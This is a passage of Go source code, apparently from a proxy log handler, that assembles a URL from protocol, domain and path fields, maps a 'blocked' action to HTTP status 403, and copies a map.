	scheme := strings.ToLower(sp.Protocol)
	if scheme != "http" && scheme != "https" {
		return sp.DestinationDomain + " " + sp.URLPath
	}
	return fmt.Sprintf("%s://%s%s", scheme, sp.DestinationDomain, sp.URLPath)
}

func proxyHTTPStatus(action string) int {
	if strings.EqualFold(action, "blocked") {
		return 403
	}
	return 200
}

func cloneMap(src map[string]any) map[string]any {
	dst := make(map[string]any, len(src))
	for k, v := range src {
		dst[k] = v
	}
	return dst
}
